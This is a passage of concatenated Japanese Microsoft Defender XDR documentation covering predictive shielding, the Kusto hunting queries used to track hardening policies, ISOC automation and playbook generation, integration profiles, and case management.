1. Defender は、侵害後のアクティビティを組織のエクスポージャー グラフに重ね合わせることで、潜在的な攻撃パスを包括的に把握できるようにします。
2. Defender は、特定されたアクティビティが影響を与える可能性がある関連資産であるブラスト半径を識別します。
3. 推論モデルは、攻撃者が受け取る可能性が最も高いパスを予測し、過去の動作、資産特性、および環境の脆弱性を考慮します。

この動的な理解により、Defender はリアクティブな応答を超えて移動でき、攻撃者が重要な資産に到達する前に、ジャストインタイム保護が可能になります。

### 予測防御措置

予測シールドでは、エンドポイントベースのアクションに Defender を使用します。 これらのアクションを使用するには、Defender for Endpoint ライセンスが必要です。 アクションの一覧については、「 [自動応答アクション](https://learn.microsoft.com/ja-jp/defender-xdr/automatic-attack-disruption#automated-response-actions)」を参照してください。

### カスタム検出で予測シールドをトリガーする

Defenderが自力でアクティブな攻撃を特定していない場合でも、カスタム検出機能を使って予測シールドを発動できます。 Defenderは攻撃状況を評価し、適切な保護アクションが利用可能かどうかを判断します。 検出の保護を有効にするには、「 [保護アクションの設定](https://learn.microsoft.com/ja-jp/defender-xdr/custom-detection-rules#configure-protection-actions)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/shield-predict-threats-manage"} -->
## Microsoft Defenderで予測シールドを管理する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/shield-predict-threats-manage
- Summary: 予測シールドの詳細を確認し、Defender for Identityで予測データを充実させ、高度なハンティングクエリでポリシー変更を追跡し、Microsoft Defenderでシールドアクションを元に戻すことができます。

重要

この記事の一部の情報は、市販される前に大幅に変更される可能性があるプレリリース製品に関するものです。 Microsoft は、ここで提供されるいかなる情報に関して、明示または黙示を問わず、いかなる保証も行いません。

Microsoft Defenderは、脅威が具体化される前に予測と軽減を行うように設計されたプロアクティブな防御戦略として、予測シールド (プレビュー) を使用します。 [予測シールドのしくみを説明して](https://learn.microsoft.com/ja-jp/defender-xdr/shield-predict-threats#how-predictive-shielding-works)、リスクを動的に推論し、攻撃者の進行を予測し、環境を強化します。

この記事では、予測データを強化し、予測シールド アクションが環境内でどのように適用されるかを理解できるように、予測シールドを管理する方法について説明します。

### 予測シールドの詳細と結果を確認する

Microsoft Defenderのインシデントの詳細ページには、組み込みの予測シールドの詳細が含まれています。 インシデント グラフとアクティビティ情報を使用して、予測シールドの影響と状態を評価します。

ヒント

予測シールド データを強化するには、Microsoft Defender for Identity センサーを使用してセキュリティ分析情報を向上させ、カバレッジを拡大することをお勧めします。 詳細については、予測型シールド データの強化 を参照してください。

#### インシデント情報を確認する

[ **インシデント** ] ページで、 **予測シールド** タグでフィルター処理して、予測シールドが適用されているインシデントを見つけます。

[Image: 予測シールドタグでフィルタリングされたインシデントリストのスクリーンショット。]

注:

インシデントとアラートの詳細にはインシデントの開始からの履歴データが表示されますが、[**アクティビティ**] タブには現在の状態のスナップショットが表示されます。 詳細については、「 [\[アクティビティ\] タブでアクションの状態を追跡する」を参照してください](https://learn.microsoft.com/ja-jp/defender-xdr/autoad-results#track-the-action-status-in-the-activities-tab-preview)。

その後、関連するインシデントを選択し、インシデント グラフを確認して [攻撃ストーリー](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-incidents#attack-story) 全体を取得し、予測シールドの影響と状態を評価できます。

[Image: インシデントグラフ、攻撃ストーリー、障害概要カードに表示されている予測シールドデータのスクリーンショット。]

アラートと中断情報を確認して、予測シールドの詳細と結果を確認することもできます。

- アラートの詳細で、[ **予測シールド** ] ラベルと、特定された特定の脅威の種類 (ランサムウェアなど) を表示します。 インシデントメール通知をサブスクライブすると、これらのタグもメールに表示されます。

    [Image: 予測シールドラベル付きのアラート詳細のスクリーンショット。]
- 中断の [概要](https://learn.microsoft.com/ja-jp/defender-xdr/autoad-results#review-the-attack-disruption-summary-card)で、このインシデントの一部として呼び出される予測シールド ポリシーの数と、すべてのポリシーにわたる強化されたデバイスの数を表示します。

    [Image: 予測シールドの詳細を表示する障害サマリー カードのスクリーンショット。]

#### アクティビティ情報を確認する

インシデントの詳細ページで、[ **アクティビティ** ] タブを選択し、[ **応答** ] カテゴリでフィルター処理して、予測シールド アクションが適用されているアクティビティのライブ スナップショットを取得します。

- **[種類**] 列を確認して、予測シールドによってトリガーされるアクションを確認します。

    この例では、予測シールドの一部として、**ユーザーの隔離**、**GPO のセキュリティ強化**、および **SafeBootのセキュリティ強化** の各アクションが適用されます。 [予測シールド アクション](https://learn.microsoft.com/ja-jp/defender-xdr/shield-predict-threats#predictive-shielding-actions)の詳細については、こちらをご覧ください。

    [Image: 反応カテゴリでフィルタリングされたアクティビティタブのスクリーンショットで、予測的なシールドアクションが表示されます。]
- [ **トリガー アラート** ] 列を選択してアラートの詳細ウィンドウを開き、予測シールド アクションの原因となったアラートを確認します。 詳細については、「 トリガーされるアラート情報を確認する」を参照してください。
- **[ポリシーの状態**] 列を確認して、現在適用されているセキュリティ強化ポリシーを確認します。

注:

**[実行者]** 列には、攻撃の中断と予測シールドのいずれのアクションについても **[攻撃の中断]** と表示されます。 予測シールドに適用される特定のアクションについては、「 [予測シールド アクション](https://learn.microsoft.com/ja-jp/defender-xdr/shield-predict-threats#predictive-shielding-actions)」を参照してください。

- 特定のアクションを選択してアクティビティの詳細ウィンドウを開きます。このウィンドウではアクティビティが説明され、関連するポリシーが現在適用されているデバイスの数が表示されます。

    [Image: 予測シールドアクションによって強化されたデバイス数を示すアクティビティ詳細ペインのスクリーンショット。]

ヒント

[ **アクティビティ** ] タブには現在のインシデントに固有のアクションが表示されますが、アクション センターにはすべてのアクティビティが表示されます。 アクション センターで予測シールド アクションを追跡するには、「 [アクション センターを使用する](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-action-center)」を参照してください。

#### トリガーされるアラート情報を確認する

特定の予測シールドアクションを引き起こしたアラートを調査するには、調査対象のアクションのトリガーアラートをインシデント詳細パネルまたはアクティビティページから選択してください。

[Image: 関連するアラートデータを表示するアラート詳細ペインのスクリーンショット。]

トリガーするアラートの詳細ウィンドウで、次の内容を確認できます。

- どの資産が危険にさらされているか。
- **アラート チェーン**からトリガーされる悪意のあるアクティビティ。
- このリスクの計算に使用される露出データ。

### 予測シールド データをエンリッチする

Microsoft Defender for Identity センサーを使用して、セキュリティの分析情報を向上させ、カバレッジを拡大することをお勧めします。 id センサーのDefenderを使用すると、ユーザー名、Active Directoryの詳細、グループ メンバーシップなどのメタデータがアラートに追加され、より実用的になります。

Defender for Identity センサーを追加するには、「[Microsoft Defender for Identityのデプロイ](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/deploy-defender-identity)」を参照してください。

#### エンリッチされたデータの例

この例は、エンリッチされたデータが予測保護を強化することを示しています:

- 環境では、Microsoft Defender for EndpointとMicrosoft Defender for Identityの両方が有効になります。
- 攻撃者がジャンプボックスに足場を得て悪意のある活動を行い、WSAというワークステーションを侵害しました。
- 強化されたデータはWSA上で疑わしいPowerShell活動を明らかにし、 **攻撃者が別のワークステーションWSBでリモート認証情報収集を行う意図があることを示しています**。
- このエンリッチメントにより、インシデントに関する予測データが追加され、さらなる侵害の意図が示されます。

[Image: インシデントにおける強化された予測シールドデータのスクリーンショットで、ユーザーおよび Active Directory の詳細を表示します。]

### 高度なハンティングでポリシーの変更を追跡する

[高度なハンティング](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-overview)を使って、デバイス上のポリシー変更やブロックされたアクティビティを調査します。

#### Remote Registry Hardening を調査する

[リモートレジストリ硬化](https://learn.microsoft.com/ja-jp/defender-endpoint/respond-machine-alerts#remote-registry-hardening)がリモートレジストリ保存を妨げたかどうかを確認するには、`ReportType`が`Prevented`に設定されている`RemoteRegistryRpcBlocked`を探してください。 `RemoteRegistryHardeningPolicyApplied`および`RemoteRegistryHardeningPolicyRemoved`イベントは、ブロックされた試行ではなくポリシーの変更を報告します。

これら3つのイベントについては、`PolicyName`は`RemoteRegistryHardening`です。

| アクションタイプ | Description |
| --- | --- |
| `RemoteRegistryRpcBlocked` | 保護されたデバイス(`ReportType` = `Prevented`)ではリモートレジストリ保存操作が禁止されました。 |
| `RemoteRegistryHardeningPolicyApplied` | デバイスはポリシー(`ReportType` = `PolicyUpdated`、 `IsPolicyOn` = `true`)を適用しました。 |
| `RemoteRegistryHardeningPolicyRemoved` | デバイスがポリシーを削除しました(`ReportType` = `PolicyUpdated`、 `IsPolicyOn` = `false`)。 |

次のクエリは、3つのイベントすべてを時間順に示します。 `YOUR_DEVICE_ID`を保護対象デバイスのDefenderデバイスIDに置き換えます。

```kusto
let affectedDevice = "YOUR_DEVICE_ID";
DisruptionAndResponseEvents
| where Timestamp > ago(7d) and DeviceId == affectedDevice
| where PolicyName == "RemoteRegistryHardening"
| where (ReportType == "Prevented" and ActionType == "RemoteRegistryRpcBlocked")
    or (ReportType == "PolicyUpdated" and ActionType in ("RemoteRegistryHardeningPolicyApplied", "RemoteRegistryHardeningPolicyRemoved"))
| project Timestamp, DeviceName, ActionType, ReportType, IsPolicyOn
| order by Timestamp asc
```

#### 有効な予測シールド強化ポリシーを追跡する

過去7日間に最新の報告ポリシー状態が有効になったドメイン内のデバイスを見つけるには、`YOUR_DOMAIN`を置き換えてください。 この例ではリモートレジストリ強化を使用しています。 別のポリシーを調査するには、 `selectedPolicy`を変更してください。

```kusto
let selectedPolicy = "RemoteRegistryHardening";
let selectedDomain = "YOUR_DOMAIN";
DisruptionAndResponseEvents
| where Timestamp > ago(7d) and ReportType == "PolicyUpdated"
| where PolicyName == selectedPolicy and DomainName =~ selectedDomain
| summarize arg_max(Timestamp, IsPolicyOn, DeviceName) by DeviceId
| where IsPolicyOn
```

#### 環境内のポリシー変更イベントを追跡する

ポリシーがいつ適用または削除されたかを確認するには、 `PolicyUpdated` イベントをクエリし、 `IsPolicyOn`を検査します。 以下の例では、GPO、Safeboot、およびリモートレジストリ強化を選択します。

```kusto
let selectedPolicies = dynamic(["GpoPrevention", "SafebootPrevention", "RemoteRegistryHardening"]);
DisruptionAndResponseEvents
| where Timestamp > ago(7d) and PolicyName in (selectedPolicies)
| where ReportType == "PolicyUpdated"
| project Timestamp, DeviceId, DeviceName, PolicyName, ActionType, IsPolicyOn
| order by Timestamp desc
```

#### 予測シールド強化ポリシーに関連するブロックされたイベントを追跡する

ポリシー変更ではなく報告された適用を表示するには、同じポリシー名を使用し、`ReportType` でフィルタリングしてください。 `Prevented` これは実行前に操作が停止されたことを意味します。 `Blocked` はアクティブな接続またはセッションが停止されたことを意味します。 フィールド定義については、 [DisruptionAndResponseEvents](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-disruptionandresponseevents-table) を参照してください。

```kusto
let selectedPolicies = dynamic(["GpoPrevention", "SafebootPrevention", "RemoteRegistryHardening"]);
DisruptionAndResponseEvents
| where Timestamp > ago(7d) and PolicyName in (selectedPolicies)
| where ReportType in ("Prevented", "Blocked")
| project Timestamp, DeviceId, DeviceName, PolicyName, ActionType, ReportType
| order by Timestamp desc
```

### 予測シールドによってトリガーされる操作を元に戻す

予測シールドの一部として適用されたアクションを元に戻すことができます。

操作を元に戻すには、次のいずれかの操作を行います。

- インシデントの [ **アクティビティ** ] タブで、元に戻す特定のアクションを選択します。
- [アクション センターからアクションを元に戻す](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-autoir-actions#undo-completed-actions)。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/siem-defender-automation"} -->
## Microsoft DefenderにおけるISOCによる自動化 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-automation
- Summary: Microsoft DefenderのISOCによる自動化ルール、プレイブック、プレイブックジェネレーター、統合プロファイル、強化されたアラートトリガーについて学びましょう。

Microsoft Defenderの統合セキュリティオペレーションセンター(ISOC)で自動化を活用し、セキュリティ運用のワークフローを効率化し、対応作業を自動化しましょう。

自動化には、自動化ルール、Logic Appsベースのプレイブック、Playbook Generator、統合プロファイル、強化されたアラートトリガーサポートが含まれます。

この記事では、 [ISOC](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)で利用可能な自動化機能、適用される要件、そして現在の制限について説明します。

[Image: 統合プロファイル、オートメーションルール、プレイブック、AI生成プレイブックバナーを含むオートメーションページのスクリーンショット。]

### 自動化機能

ISOCによる自動化は、セキュリティチームが繰り返し作業を減らし、対応アクションを標準化し、対応するアラートやインシデントワークフローの自動化を支援します。

| Capability | Description |
| --- | --- |
| 自動化ルール | サポートされたアラートおよびインシデントワークフローに対して自動化されたアクションをトリガーします。 |
| Logic Appsベースのプレイブック | Azure Logic Appsで構築されたレスポンスワークフローを実行しましょう。 |
| プレイブックジェネレーター | Defenderポータルで自然言語から生成されたプレイブックを作成しましょう。 |
| 統合プロファイル | 生成されたプレイブックで使用されるMicrosoftおよびサードパーティAPI接続を設定しましょう。 |
| 拡張アラート トリガー | TriggerはDefenderポータル体験全体で対応するアラート条件からプレイブックを生成しました。 |

### 自動化ルール

自動化ルールは、自動化がいつ実行され、どのアクションが取られるかを定義します。 自動化ルールを使ってプレイブックを実行したり、アラートやインシデントプロパティを更新したり、標準化された対応ロジックを適用したりします。

### プレイブックとプレイブックジェネレーター

プレイブックは応答アクションを自動化します。 AutomationはLogic Appsベースのプレイブックおよび生成されたプレイブックをDefenderポータルでサポートしています。

Playbook Generatorは自然言語からプレイブックを作成します。 希望する自動化ワークフローを説明すれば、その体験がコードベースのプレイブックを生成し、それをレビュー・テスト・保存・有効化できます。

生成されたプレイブックは統合プロファイルを使ってMicrosoftやサードパーティのAPIに接続できます。 外部サービスを呼び出すプレイブックを作成または実行する前に、必要な統合プロファイルを設定してください。

### ワークスペースの要件

ワークスペースの要件は自動化のシナリオによって異なります。

| Scenario | ワークスペース要件 |
| --- | --- |
| Microsoftデータ上の自動化 | Microsoft Sentinel ワークスペースは必須ではありません。 |
| Log Analyticsを通じて取り込まれた第三者データの自動化 | [Microsoft Sentinel](https://learn.microsoft.com/ja-jp/azure/sentinel/quickstart-onboard)ワークスペースが必要です。 |

### 役割と権限

Defenderポータルの自動化はUnified RBACを使用しています。

自動化には以下の権限が利用可能です:

| 許可 | アクセス レベル |
| --- | --- |
| **自動化管理者** | **実行の低** / **中** / **高** |
| **オートメーションルール** | **読む** / **書く** |
| **自動化統合** | **読む** / **書く** |
| **自動化プレイブック** | **読む** / **書く** |

ユーザーが必要な自動化操作に必要な権限を持っているか確認してください。

### 制限事項

生成されたプレイブックおよび強化されたアラートトリガー自動化には以下の制限が適用されます。

#### プレイブックの制限事項

生成されるプレイブックには、次の制限があります。

- プレイブック作成にはPythonのみがサポートされています。
- 生成されたプレイブックは現在、アラートやインシデントケースを入力としてサポートしています。
- 1人のユーザーは一度に1つのプレイブックしか編集できません。
- 外部ライブラリは現在サポートされていません。
- ユーザーは生成されたコードを手動で確認し検証する必要があります。
- 1つのテナントで最大100個のプレイブックを作成できます。
- 各プレイブックは最大5,000行まで持つことができます。
- プレイブック1回あたりの最大実行時間は10分です。
- テナントあたり1日最大800万のAIインタラクショントークン。
- プレイブックのネストはサポートされていません。 プレイブックは別のプレイブックを呼び出すことはできません。

#### 連携プロファイルの制限

統合プロファイルには、次の制限があります。

- 生成されたプレイブックが使用する前に、Microsoft GraphおよびAzure Resource Managerの統合プロファイルを設定する必要があります。
- カスタム統合プロファイルはOAuth2クライアント認証情報、APIキー、AWS認証、ユーザーとパスワード、ベアラー/JWT認証、Hawkをサポートしています。
- カスタム統合プロファイルのAPIのURLや認証方法は作成後に変更できません。
- テナントごとに最大500の統合プロファイルを設定できます。

#### 強化されたアラートトリガー制限

拡張アラート トリガー ルールには、次の制限があります。

- 強化アラートトリガールールは優先順位付けをサポートしていません。
- 利用可能な行動は生成されたプレイブックの実行やアラートの更新に限られています。
- サードパーティデータの自動化については、必要な権限を持つMicrosoft Sentinelワークスペースのみを選択できます。
- テナントごとに最大500のアクティブオートメーションルールを作成できます。
- ルールごとに 1 つのアクションを実行できます。

### 自動化の正常性を監視（プレビュー）

高度なハンティングで [SOCHealth](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-sochealth-table) テーブルを使って、オートメーションが期待どおりに動作したか確認してください。 Microsoft Defender アクションとして実行される各アクションおよびプレイブックは、開始時と終了時を記録します。 ヘルス記録はまた、失敗の原因、アクションやプレイブックの開始点、実行対象オブジェクトも特定します。 SOCHealth 監視の概要については、「[Microsoft Defender ポータルの SOCHealth 監視](https://learn.microsoft.com/ja-jp/defender-xdr/sochealth-overview)」を参照してください。 ステップバイステップのガイダンスについては、「[Microsoft Defender における自動化の正常性を監視する](https://learn.microsoft.com/ja-jp/defender-xdr/sochealth-monitor-automation)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/siem-defender-automation-integrations"} -->
## Microsoft DefenderにおけるISOCとの自動化統合 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-automation-integrations
- Summary: Microsoft DefenderでISOCとの自動化統合を使い、ファーストパーティおよびサードパーティサービスと接続して自動化されたセキュリティ対応を実現する方法を学びましょう。

Microsoft Defenderの統合セキュリティオペレーションセンター(ISOC)との自動化統合を利用して、自動化されたワークフローをMicrosoftおよびサードパーティサービスに接続しましょう。

自動化統合は、事前構築された統合の集中カタログを提供します。 自動化統合を設定するには、統合プロファイルを作成します。

統合プロファイルには、サポートされたプレイブックや自動化ワークフローで外部サービスに接続するためのプロバイダー、認証方法、接続の詳細が保存されます。

自動化統合により、自動応答ワークフローを構築または管理する SOC エンジニア、自動化管理者、高度なセキュリティ アナリストの手動セットアップ作業が削減されます。

### 自動化の統合のしくみ

Playbook[はAzure Logic Apps](https://learn.microsoft.com/ja-jp/azure/logic-apps/logic-apps-overview)で構築されたワークフローに基づいています。 プレイブックでは、コネクタと統合を使用して、自動化されたワークフロー中に他のサービスと対話できます。

オートメーション統合は、サポートされているプロバイダーが必要とする接続入力を構成するためのガイド付き方法を提供します。 必要な入力は、プロバイダーと認証の種類によって異なります。 統合を構成したら、サポートされているプレイブックまたは自動化シナリオで統合を使用して、ワークフローをターゲット サービスに接続します。

自動化の統合では、次の機能をサポートできます。

- SOCで使用されるMicrosoft サービスなどの**ファーストパーティサービス**。
- パートナーやベンダーサービスなど、エンリッチメント、チケット作成、コミュニケーション、または対応に使用される**サードパーティサービス**。
- 自動化体験が必要な最小接続情報の入力を求める、**標準搭載のシナリオ**。

Important

プロバイダー固有のセットアップ手順、値、アクセス許可、トラブルシューティング のガイダンスは、各プロバイダーによって所有されています。 特定のサービスの詳細なセットアップ手順が必要な場合は、プロバイダーの公式ドキュメントを使用します。

### 前提条件

開始する前に、次の要件が満たされていることを確認します。

- お客様のテナントは[ISOC の対象です](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)。
- **オートメーション統合**の統合RBAC権限に対する**読み取り**および**書き込み**アクセス権があります。
- プロバイダーサービスには認証や自動化シナリオに必要な操作を行うための権限があります。
- サードパーティの自動化には[Microsoft Sentinel Workspace](https://learn.microsoft.com/ja-jp/azure/sentinel/quickstart-onboard)があります。

### サポートされている認証の種類

統合に使用できる認証オプションは、選択したプロバイダーによって異なります。 自動化体験では、選択した認証タイプに必要な項目を入力するよう促されます。

一般的な認証パターンは次のとおりです。

| 認証の種類 | 次の場合に使用します。 | 一般的な入力 |
| --- | --- | --- |
| API キー | プロバイダーは、API への要求を承認するキーまたはトークンを発行します。 | API キーまたはトークン、場合によってはサービス URL またはリージョン。 |
| OAuth 2.0 | プロバイダーは、OAuth フローを介した委任された承認またはアプリ ベースの承認をサポートします。 | プロバイダーに応じて、サインイン、同意、クライアントの詳細、スコープ、またはリダイレクト構成。 |

organizationのセキュリティ要件とプロバイダーのガイダンスに従って、資格情報を保存してローテーションします。 自動化シナリオに必要な最小限の特権のアクセス許可を使用します。

### 統合プロファイルを作成する

事前定義されたプロバイダー統合のための統合プロファイルを作成するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. **Create**&gt;**統合プロファイル**を選択します。
4. **事前定義されたプロバイダー統合** を選択します。

[Image: 統合プロファイル作成時に利用可能なあらかじめ定義されたプロバイダー統合のスクリーンショット。]

1. 接続したいプロバイダーを選択してください。
2. **次へ**を選択します。
3. **統合名**に統合プロファイルの名前を入力します。
4. 必要に応じて、チームが統合の目的を理解するのに役立つ説明を入力してください。
5. **認証の詳細**に、選択したプロバイダーの必要な認証情報を入力してください。

    必要な項目はプロバイダーと認証方法によって異なります。 プロバイダーはAPIドメイン、APIトークン、OAuth 2.0の詳細、またはその他のプロバイダー固有の値を必要とする場合があります。 プロバイダーごとのガイダンスについては、利用可能な場合は **「詳細を学ぶ** 」リンクを選択してください。
6. **次へ**を選択します。
7. 概要ページを確認します。

    [Image: 統合プロファイル作成前の統合プロファイル概要を示すスクリーンショット。]
8. **を選択して**を作成します。

### セキュリティに関する考慮事項

運用環境で自動化統合を使用する前に、次の考慮事項を確認してください。

- **権限**: 特定のプレイブック操作に必要な権限のみを付与します。
- **認証情報の保存**:シークレットを承認された安全な場所に保存します。 プレイブックやドキュメントでシークレットをハードコードしないでください。
- **認証情報のローテーション**:組織のポリシーに従ってAPIキー、クライアントシークレット、トークンをローテーションします。
- **監査可能性**:可能な限り名前付きサービスアカウントやアプリのIDを使用して、チームが自動化されたアクションを監査できるようにします。
- **スコープ**:統合をオートメーションシナリオで必要とされるテナント、ワークスペース、キュー、またはリソースに限定します。
- **テスト:**アクティブなレスポンスワークフローで使用する前に、非本番インシデントやサンプルデータとの統合をテストします。

### プロバイダードキュメントを使用する場合

この記事を使って、自動化統合の体験、認証パターン、高レベルのセットアップフローを理解しましょう。 必要に応じ、プロバイダーのドキュメントを使用します。

- 正確な API キーの作成手順。
- OAuth アプリの登録値。
- プロバイダー固有のアクセス許可名。
- リージョン固有のエンドポイント。
- プロバイダー側エラーのトラブルシューティング手順。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/siem-defender-case-management"} -->
## Microsoft Defenderポータルにおけるケース管理 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-case-management
- Summary: Microsoft Defenderポータルのケース管理が、セキュリティオペレーションチームがインシデントケースや一般的なケースをタスク、証拠、活動履歴、ワークフロー追跡で管理するのをどのように支援しているかを学びましょう。

Microsoft Defenderのケース管理は、セキュリティオペレーションチームがMicrosoft Defenderポータル上でSecOps業務をネイティブに管理するのに役立ちます。 ケースとは、調査のコンテキスト、コラボレーション、タスク、証拠、活動履歴、ワークフローの追跡をまとめ、チームがDefenderポータルを離れずに作業を管理できるセキュリティ運用の作業項目です。

ケースマネジメントは以下のケースタイプをサポートしています:

- **インシデント ケース**: 関連するインシデント活動から作成され、アナリストがセキュリティ インシデントを調査、管理、解決するのに役立つケース。
- **汎用ケース**: SecOps の作業、コラボレーション、タスク、およびインシデント対応ワークフロー外のフォローアップを追跡するために、手動で作成されるケース。

Note

インシデントケースは、Microsoft Defenderポータルでのインシデント管理に推奨される経験です。 レガシーインシデント体験は引き続き利用可能です。

[Image: Microsoft Defender ポータルの [ケース] ページのスクリーンショット。]

### ケース管理とは

ケース管理を使えば、DefenderポータルでSecOps案件を作成・管理できます。 ケースはセキュリティオペレーションチームが業務を標準化し、協力を促進し、所有権を追跡し、意思決定や行動の記録を保持するのに役立ちます。

作業管理のユースケースは以下の通りです:

- セキュリティインシデントの調査と対応。
- 一般的なSecOpsの作業を追跡しています。
- アナリストの業務と所有権の調整。
- 調査記録、決定、添付ファイル、活動履歴の記録。
- ケースの変更や運用成果の監査と報告。

### ケースマネジメント機能

ケース管理機能は、ケース タイプ、ライセンス、オンボードの状態によって異なります。

ケースマネジメントには以下のような機能が含まれます:

- ケースページでケースを閲覧・管理 **できます** 。
- ケースリスト内の列をフィルター、ソート、検索、エクスポート、カスタマイズできます。
- 状況、優先度、譲受者、タグ、説明、SLAポリシーなどのケース詳細を管理します。
- 所有権、期限、優先順位、状況、説明、クロージングノートの追跡タスクを追加しましょう。
- コメントや活動履歴を使って調査記録や監査ケースの変更を記録しましょう。
- 添付ファイルをアップロードしてレビューしてください。
- 関連のある物件があれば、その件をレビューしてください。
- カスタムフィールドやSLAポリシーをケーステンプレートで設定しましょう。
- `SecurityCaseEvent` テーブルを使用して、Log Analytics でケース アクティビティを監査、保持、レポートします。
- RBACを使って症例へのアクセスを管理しましょう。

インシデントケースには、攻撃のストーリー、アラート、資産、調査、証拠、活動、対応行動などのインシデント調査の文脈も含まれます。

インシデント事例には、エージェンティック セッションも含まれる場合があります。 アナリストはインシデントケースからサポートされたエージェントプレイブックを実行し、エージェントセッションの状況を追跡し、ケース経験からセッション出力をレビューできます。

### Requirements

ケース管理を利用するには、テナントがMicrosoft Defenderポータルにオンボーディングされている必要があります。 ケースはDefenderポータルでのみ利用可能で、AzureポータルのMicrosoft Sentinelエクスペリエンスでは利用できません。

ケース管理は、対象となるMicrosoft DefenderおよびMicrosoft Sentinelの顧客が利用可能です。 要件はケース管理のシナリオ、ケースタイプ、ライセンス、テナント構成によって異なります。

#### ISOC ケース管理

[統合セキュリティオペレーションセンター(ISOC)](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)の顧客にとって、インシデントケースや汎用ケースはISOCワークスペースや接続されたMicrosoft Sentinelワークスペースを必要としません。

#### Microsoft Sentinel ワークスペースベースのケース管理

Microsoft Sentinel ワークスペースのデータ、Sentinel取り込みデータ、その他のMicrosoft Sentinel workspace機能に依存するケース管理シナリオには、接続されたMicrosoft Sentinel workspaceが必要です。

Microsoft Sentinelの顧客については、「[Microsoft SentinelをDefenderポータルに接続](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-onboard)する」をご覧ください。

ケース管理機能へのアクセスを許可するために、[Microsoft Defenderの統一ロールベースアクセス制御(RBAC)](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)またはMicrosoft Sentinelロールを使用してください。

権限はケースタイプやテナント構成によって異なります。

#### インシデント ケースの権限

インシデントケースはMicrosoft Defenderのインシデントと同じ権限モデルを使用します。

インシデントケースを扱うには、以下のいずれかのMicrosoft Defender統一RBAC権限が必要です:

| 許可 | Access |
| --- | --- |
| **セキュリティデータ読み取り** | インシデントケースを閲覧。 |
| **セキュリティデータ管理** | インシデントケースの閲覧と管理。 |

インシデントケースの権限設定とスコープ設定は、レガシーインシデント体験と同じ権限モデルに従っています。

詳細については、「[Microsoft Defender統合ロールベースのアクセス制御 (RBAC)」を](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)参照してください。

#### 一般的なケース権限

| 汎用事例の特徴 | Microsoft Defender の統合 RBAC | Microsoft Sentinel ロール |
| --- | --- | --- |
| 一般的なケース、ケース詳細、タスク、コメント、ケース監査を見る | セキュリティ操作 &gt; セキュリティ データの基本 (読み取り) | Microsoft Sentinel 閲覧者 |
| 汎用ケースやケースタスクの作成・管理、ケースの割り当て、ケースプロパティの更新 | セキュリティ操作 &gt; アラート (管理) | Microsoft Sentinel レスポンダー |
| ケーステンプレート、カスタムフィールド、SLAポリシー、ケースワークフロー設定の設定を行ってください | 認証および設定 &gt; コアセキュリティ設定(管理) | Microsoft Sentinel 共同作成者 |

### ケースの管理

Defenderポータルの**ケース**ページを使って、ケースの閲覧と管理をしてください。 ケースリストから、アナリストはフィルタリング、ソート、検索、エクスポート、カラムのカスタマイズ、調査や対応作業のためにケースを開くことができます。

ケース管理はケースタイプによって異なります:

- インシデント対応のワークフローについては、[Microsoft Defenderポータルの「インシデントケース管理](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incident-cases)」をご覧ください。
- 一般的なSecOpsケースワークフローについては、[Microsoft Defenderポータルの「一般的なケース管理](https://learn.microsoft.com/ja-jp/defender-xdr/manage-cases)」をご覧ください。

### ケーステンプレートの設定

ケーステンプレートを使って、対応するケースタイプのケース管理設定を設定しましょう。 ケーステンプレートは管理者がカスタムフィールドやSLAポリシーを設定できるようにします。

テンプレートの機能はケースタイプによって異なります。 ステップバイステップのガイダンスについては、[Microsoft Defenderポータルのケーステンプレートの設定](https://learn.microsoft.com/ja-jp/defender-xdr/manage-case-templates)をご覧ください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/siem-defender-configure-integration-profiles"} -->
## 生成されたプレイブックの統合プロファイルを構成する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-configure-integration-profiles
- Summary: Microsoft Defender ポータル内で生成されたプレイブックの統合プロファイルを構成する方法を説明します。

統合プロファイルは、生成されたプレイブックで使用される API 接続の詳細を定義します。 Microsoft やサードパーティのサービスを呼び出す生成されたプレイブックを作成または実行する前に、統合プロファイルを構成してください。

各統合プロファイルには、基本 API URL、認証方法、必要な認証情報などの接続詳細が含まれます。

### Prerequisites

開始する前に次の点を確認します。

- [Microsoft Defenderポータル](https://security.microsoft.com/)にアクセスできます。
- **オートメーション統合**の統合RBAC権限に対する**読み取り**および**書き込み**アクセス権があります。
- ターゲット API に必要な資格情報を持っています。
- Log Analyticsを通じて取り込まれたサードパーティデータの自動化を行うには、[Microsoft Sentinel Workspace](https://learn.microsoft.com/ja-jp/azure/sentinel/quickstart-onboard)が必要です。

### 統合プロファイルを作成する

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **[Microsoft Sentinel]**&gt;**[構成]**&gt;**[自動化]** に移動します。
3. [ **統合プロファイル** ] タブを選択します。
4. **作成**を選択します。
5. 統合名を入力します。
6. 説明を入力してください。
7. サービスの基本 API URL を入力してください。
8. 認証方法を選択します。

    サポートされている認証方法には以下が含まれます:

    - OAuth2 クライアント認証情報
